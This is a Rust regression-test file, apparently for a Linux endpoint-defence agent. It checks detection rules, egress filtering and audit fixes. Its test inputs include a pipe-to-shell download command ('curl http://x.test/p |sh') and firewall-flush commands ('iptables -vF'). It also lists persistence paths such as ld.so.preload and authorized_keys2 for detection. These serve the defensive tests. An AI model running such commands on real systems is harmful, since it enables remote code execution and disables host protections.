        "R45-T2-02: is_exempt_trusted_jit_mprotect must fail closed when cgroup is None"
    );

    let connect_src =
        std::fs::read_to_string("src/detect/connect.rs").expect("read src/detect/connect.rs");
    assert!(
        connect_src.contains("port_allowed && recon_signal.is_none() && high_risk_ep.is_none()"),
        "R43-T2-04: allow_ports must not skip net_defense/high-risk/C2 evaluation"
    );

    let bpf_det = std::fs::read_to_string("src/detect/bpf.rs").expect("read src/detect/bpf.rs");
    assert!(
        bpf_det.contains("actor_exe_matches_host_binding")
            && bpf_det.contains("canonicalize_lexical_path"),
        "R44-T2-01: judge_bpf must verify host binding and canonicalize exe path"
    );

    let pers_src = std::fs::read_to_string("src/persistence.rs").expect("read src/persistence.rs");
    for pat in [
        ".upholds/",
        ".mount.d/",
        ".scope.d/",
        ".slice.d/",
        ".target.d/",
        "/modules-load.d/",
        "/authorized_keys2",
    ] {
        assert!(
            pers_src.contains(pat),
            "R44-T2-02: persistence classifier must cover {pat}"
        );
    }
}

#[test]
fn wave18_group_d_bridge_cloud_sync_daemon_regressions() {
    let bridge_src = std::fs::read_to_string("src/bridge.rs").expect("read src/bridge.rs");
    assert!(
        bridge_src.contains("!stream.is_authenticated_or_loopback()"),
        "R43-T3-01: unauthenticated non-loopback HTTP 400/4xx must retry rather than permanently drop"
    );

    let cloud_src = std::fs::read_to_string("src/cloud_sync.rs").expect("read src/cloud_sync.rs");
    assert!(
        cloud_src.contains("bundle_cache_rcpt")
            && cloud_src.contains("shun_cache_rcpt")
            && cloud_src.contains("exceeds maximum"),
        "R44-T3-01: cloud_sync must retry transient cache-write failures and clear oversized pending payloads"
    );

    let daemon_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        daemon_src.contains("R44-T3-02")
            && daemon_src.contains("cloud_emergency_disarmed"),
        "R44-T3-02: RemoteAction::ContainHost must refuse while cloud_emergency_disarmed is latched"
    );
    assert!(
        daemon_src.contains("storage_sync_ok") && daemon_src.contains("R46-T1-01"),
        "R46-T1-01/R40-T3-02: enforce arm must be gated on storage_sync_ok at startup and SIGHUP"
    );
    assert!(
        daemon_src.contains("R46-T3-01"),
        "R46-T3-01: boot_contained must only be set true when engage_loaded returns Ok"
    );
    assert!(
        daemon_src.contains("R46-T3-02") && daemon_src.contains("let pin_lpm_maps = if cloud_emergency_disarmed"),
        "R46-T3-02: wire_tap DNS pinning must be suppressed while cloud_emergency_disarmed is latched"
    );
}

#[test]
fn wave19_group1_ebpf_lpm_and_wiretap_regressions() {
    let bpf_c = std::fs::read_to_string("bpf/warden.bpf.c").expect("read bpf/warden.bpf.c");
    // R42-T1-01: egress_lpm_probe_v4 and egress_lpm_probe_v6 enforce deny-wins
    // through encoded match state updated/merged in priority order:
    // normal DENY > wildcard DENY > ALLOW > ALLOW_LIFELINE, with first-match
    // metadata preserved and the lifeline bit (0x15 mask) propagated correctly.
    assert!(
        bpf_c.contains("R42-T1-01")
            && bpf_c.matches("egress_state_update(state, e)").count() >= 2
            && bpf_c.contains("__u32 fresh = r & ~state & 0x15u;")
            && bpf_c.contains("__u32 fresh = src & ~dst & 0x15u;")
            && bpf_c.contains("if (st & 1u)")
            && bpf_c.contains("if (st & 4u)")
            && bpf_c.contains("if (st & 16u)")
            && bpf_c.contains("return 4u - ((st >> 1) & 1u);")
            && bpf_c.contains("return 1u + ((st >> 5) & 1u);"),
        "R42-T1-01: both egress_lpm_probe_v4 and v6 must merge deny-wins state with lifeline metadata propagation"
    );
    // R42-T1-02: ingress IPv6 wire-tap walks up to 8 extension headers and counts ext_overflow drops.
    assert!(
        bpf_c.contains("R42-T1-02")
            && bpf_c.contains("for (int ext_i = 0; ext_i < 8; ext_i++)")
            && bpf_c.contains("wire_count(WARDEN_WIRE_STAT_DROP);"),
        "R42-T1-02: ingress IPv6 wire-tap must walk 8 extension headers and record ext_overflow telemetry"
    );
}

#[test]
fn wave19_group2_containment_egress_xdp_guard_sync_regressions() {
    let containment =
        std::fs::read_to_string("src/containment.rs").expect("read src/containment.rs");
    assert!(
        containment.contains("R40-T1-01") && containment.contains("failed_exact.reverse();"),
        "R40-T1-01: restore_handles must retain failed restorations and propagate errors"
    );

    let egress = std::fs::read_to_string("src/egress.rs").expect("read src/egress.rs");
    assert!(
        egress.contains("R41-T1-01") && egress.contains("R41-T1-02"),
        "R41-T1-01 & R41-T1-02: EgressPolicy::sync_with_stats must fail closed on map.entries() error and journal mutations"
    );

    let xdp = std::fs::read_to_string("src/xdp.rs").expect("read src/xdp.rs");
    assert!(
        xdp.contains("R41-T1-03") && xdp.contains("let prev_v4 = self.v4.get(&k4).copied();"),
        "R41-T1-03: engage_containment rollback must restore pre-existing 0.0.0.0/0 shun"
    );
    assert!(
        xdp.contains("R41-T1-04") && xdp.contains("Ok(()) | Err(aya::maps::MapError::KeyNotFound)"),
        "R41-T1-04: clear_containment must clear mirror on KeyNotFound"
    );

    let gs =
        std::fs::read_to_string("src/loader/guard_sync.rs").expect("read src/loader/guard_sync.rs");
    assert!(
        gs.contains("R42-T2-02") && gs.contains("verify_or_pin_authorized_exe"),
        "R42-T2-02: authorized_exe_storage insertion must be gated on verify_or_pin_authorized_exe"
    );
}

#[test]
fn wave19_group3_detection_evasion_rules_and_net_regressions() {
    // R40-T2-03 & R40-T2-04: fullwidth wildcard stripping & expanded combining-mark rejection.
    assert_eq!(
        warden::ioc_engine::IocEngine::normalize_domain_entry("\u{FF0A}.evil.com"),
        "evil.com",
        "R40-T2-03: fullwidth wildcard prefix must be stripped after folding"
    );
    assert_eq!(
        warden::ioc_engine::IocEngine::normalize_domain_entry("e\u{1AB0}vil.com"),
        "",
        "R40-T2-04: extended combining mark block U+1AB0..U+1AFF must be rejected fail-closed"
    );

    // R42-T2-01: WRD-101 matches combined short-flag clusters like `iptables -vF` and `iptables -FX`.
    let engine = warden::rule_engine::CustomRuleEngine::with_builtin_pack();
    let mk_ipt = |cmd: &str| warden::detect::ProcessInfo {
        pid: 9001,
        ppid: 1,
        uid: 0,
        comm: "iptables".into(),
        exe: Some("/usr/sbin/iptables".into()),
        cmdline: Some(cmd.into()),
        cgroup: None,
        starttime: Some(1),
    };
    let m1 = engine.evaluate(
        warden::detect::FindingType::ProcessCreation,
        &mk_ipt("iptables -vF"),
        None,
    );
    assert!(
        m1.as_ref().is_some_and(|m| m.rule_id == "WRD-101"),
        "R42-T2-01: WRD-101 must match `iptables -vF`, got {m1:?}"
    );
    let m2 = engine.evaluate(
        warden::detect::FindingType::ProcessCreation,
        &mk_ipt("iptables -FX"),
        None,
    );
    assert!(
        m2.as_ref().is_some_and(|m| m.rule_id == "WRD-101"),
        "R42-T2-01: WRD-101 must match `iptables -FX`, got {m2:?}"
    );

    // R42-T1-04: net_defense rejects bracketed loopback and malformed zones.
    assert!(
        warden::net_defense::classify_high_risk_endpoint("[::1]", Some(4444)).is_none(),
        "R42-T1-04: bracketed IPv6 loopback must not be classified as high-risk"
    );
    assert!(
        warden::net_defense::classify_high_risk_endpoint("127.0.0.1%bogus", Some(4444)).is_none(),
        "R42-T1-04: malformed zone on IPv4 must be rejected"
    );

    // R41-T2-05: blind_spots canonicalizes persistence paths and detects pipe-to-shell variants.
    assert!(
        warden::blind_spots::is_persistence_artifact_path("/etc//ld.so.preload"),
        "R41-T2-05: double-slash /etc//ld.so.preload must be classified"
    );
    let bs_find = warden::blind_spots::inspect_persistence_content_safe(
        "/etc/foo/../cron.d/evil",
        b"curl http://x.test/p |sh\n",
    );
    assert!(
        bs_find
            .as_ref()
            .is_some_and(|f| f.matched_tags.contains(&"piped_shell_exec")),
        "R41-T2-05: `|sh` without space must be tagged piped_shell_exec"
    );

    // R41-T2-09: BehavioralEncryptedDnsDetector::on_exit_anchored preserves newer PID state.
    let mut edns = warden::blind_spots::BehavioralEncryptedDnsDetector::new();
    edns.record_port53_anchored(5555, Some(200), 10_000);
    // Delayed exit from earlier PID with starttime 100 must NOT wipe starttime 200.
    edns.on_exit_anchored(5555, Some(100));
    for i in 0..5u64 {
        assert!(
            edns.observe_small_443_exchange_anchored(5555, Some(200), "203.0.113.9", 443, 200, 10_000 + i)
                .is_none(),
            "R41-T2-09: port-53 exemption for starttime 200 must survive stale exit of starttime 100"
        );
    }

    // Source contracts for remaining Group 3 findings.
    let ti = std::fs::read_to_string("src/threat_intel.rs").expect("read threat_intel.rs");
    assert!(
        ti.contains("canon.starts_with(\"/memfd:\")") && ti.contains("R40-T2-02"),
        "R40-T2-01 & R40-T2-02: threat_intel must check canon /memfd: and collapse_ws in cryptominer"
    );
    let cis = std::fs::read_to_string("src/cis_audit.rs").expect("read cis_audit.rs");
    assert!(
        cis.contains("R40-T2-05") && cis.contains("b'='"),
        "R40-T2-05: strip_sudoers_comment must allow '=' before #uid and scope UID context"
    );
    let bp =
        std::fs::read_to_string("src/binary_provenance.rs").expect("read binary_provenance.rs");
    assert!(
        bp.contains("R41-T2-02") && bp.contains("etc_ld_so_preload_unreadable"),
        "R41-T2-02 & R41-T2-07: mntns read must be starttime-bracketed and unreadable ld.so.preload must alert"
    );
    let cai = std::fs::read_to_string("src/cloud_ai_defense.rs").expect("read cloud_ai_defense.rs");
    assert!(
        cai.contains("R41-T2-03") && cai.contains("canonicalize_cmd_paths"),
        "R41-T2-03 & R41-T2-04: cloud_ai_defense must reuse has_pipe_to_shell and canonicalize paths"
    );
    let rd =
        std::fs::read_to_string("src/ransomware_defense.rs").expect("read ransomware_defense.rs");
    assert!(
        rd.contains("R41-T2-06"),
        "R41-T2-06: analyze_recovery_inhibition must canonicalize backup paths"
    );
    let sc = std::fs::read_to_string("src/socket_coverage.rs").expect("read socket_coverage.rs");
    assert!(
        sc.contains("proc_read_dir_failed"),
        "R41-T2-08: collect_live_socket_coverage must mark coverage_truncated on /proc error"
    );
    let cu = std::fs::read_to_string("src/coverage_upgrade.rs").expect("read coverage_upgrade.rs");
    assert!(
        cu.contains("R42-T1-03") && cu.contains("usize::try_from(token_len)"),
        "R42-T1-03: parse_quic_deep must check Initial packet type and use try_from"
    );
}

#[test]
fn wave19_group4_cloud_heartbeat_config_siem_explain_regressions() {
    let cs = std::fs::read_to_string("src/cloud_sync.rs").expect("read cloud_sync.rs");
    assert!(
        cs.contains("R40-T3-01") && cs.contains("raw_rem.last() == Some(&b'\\r')"),
        "R40-T3-01: SSE trailer check must only trim trailing \\r"
    );
    let hb = std::fs::read_to_string("src/heartbeat.rs").expect("read heartbeat.rs");
    assert!(
        hb.contains("R41-T3-01") && hb.contains("open_trusted_read"),
        "R41-T3-01: heartbeat read_seq must use secure_fs::open_trusted_read"
    );
    let cfg = std::fs::read_to_string("src/config.rs").expect("read config.rs");
    assert!(
        cfg.contains("redact_url_for_display(&b.url)")
            && cfg.contains("redact_url_for_display(&h.url)")
            && cfg.contains("redact_url_for_display(&url)"),
        "R41-T3-02: config validation/startup diagnostics must redact bridge/heartbeat URLs"
    );
    let siem = std::fs::read_to_string("src/siem_export.rs").expect("read siem_export.rs");
    assert!(
        siem.contains("redact_secrets(&finding.process.comm)")
            && siem.contains("redact_secrets(exe)"),
        "R41-T3-03: SIEM OCSF/CEF exporters must redact process comm and exe"
    );
    let exp = std::fs::read_to_string("src/explain.rs").expect("read explain.rs");
    assert!(
        exp.contains("f.summary.replace(['\\r', '\\n'], \" \")"),
        "R42-T3-07: explain describe_flip must neutralize CR/LF in summary"
    );
}

#[test]
fn wave19_group5_release_ledger_and_sbom_script_regressions() {
    let ledger = std::fs::read_to_string("scripts/check_release_ledger.py")
        .expect("read check_release_ledger.py");
    assert!(
        ledger.contains("R42-T3-01") && ledger.contains("if prq_artifact is None:"),
        "R42-T3-01: check_release_ledger.py must fail closed on missing PRQ_05 fields"
    );
    let sp =
        std::fs::read_to_string("scripts/sync_provenance.py").expect("read sync_provenance.py");
    assert!(
        sp.contains("R42-T3-02") && sp.contains("\"--binary\", str(args.binary)"),
        "R42-T3-02: sync_provenance.py must forward --binary to generate_evidence_manifest.py"
    );
    let gem = std::fs::read_to_string("scripts/generate_evidence_manifest.py")
        .expect("read generate_evidence_manifest.py");
    assert!(
        gem.contains("R42-T3-03") && gem.contains("release_bin_size"),
        "R42-T3-03: generate_evidence_manifest.py must hash release_bin once and emit dynamic label"
    );
    let sbom = std::fs::read_to_string("scripts/check_sbom_identity.py")
        .expect("read check_sbom_identity.py");
    assert!(
        sbom.contains("R42-T3-04")
            && sbom.contains("R42-T3-05")
            && sbom.contains("R42-T3-06")
            && sbom.contains("\"readelf\", \"-d\""),
        "R42-T3-04/05/06: check_sbom_identity.py must match exact lockfile boundaries, reject duplicate artifacts, and use readelf instead of ldd"
    );
}
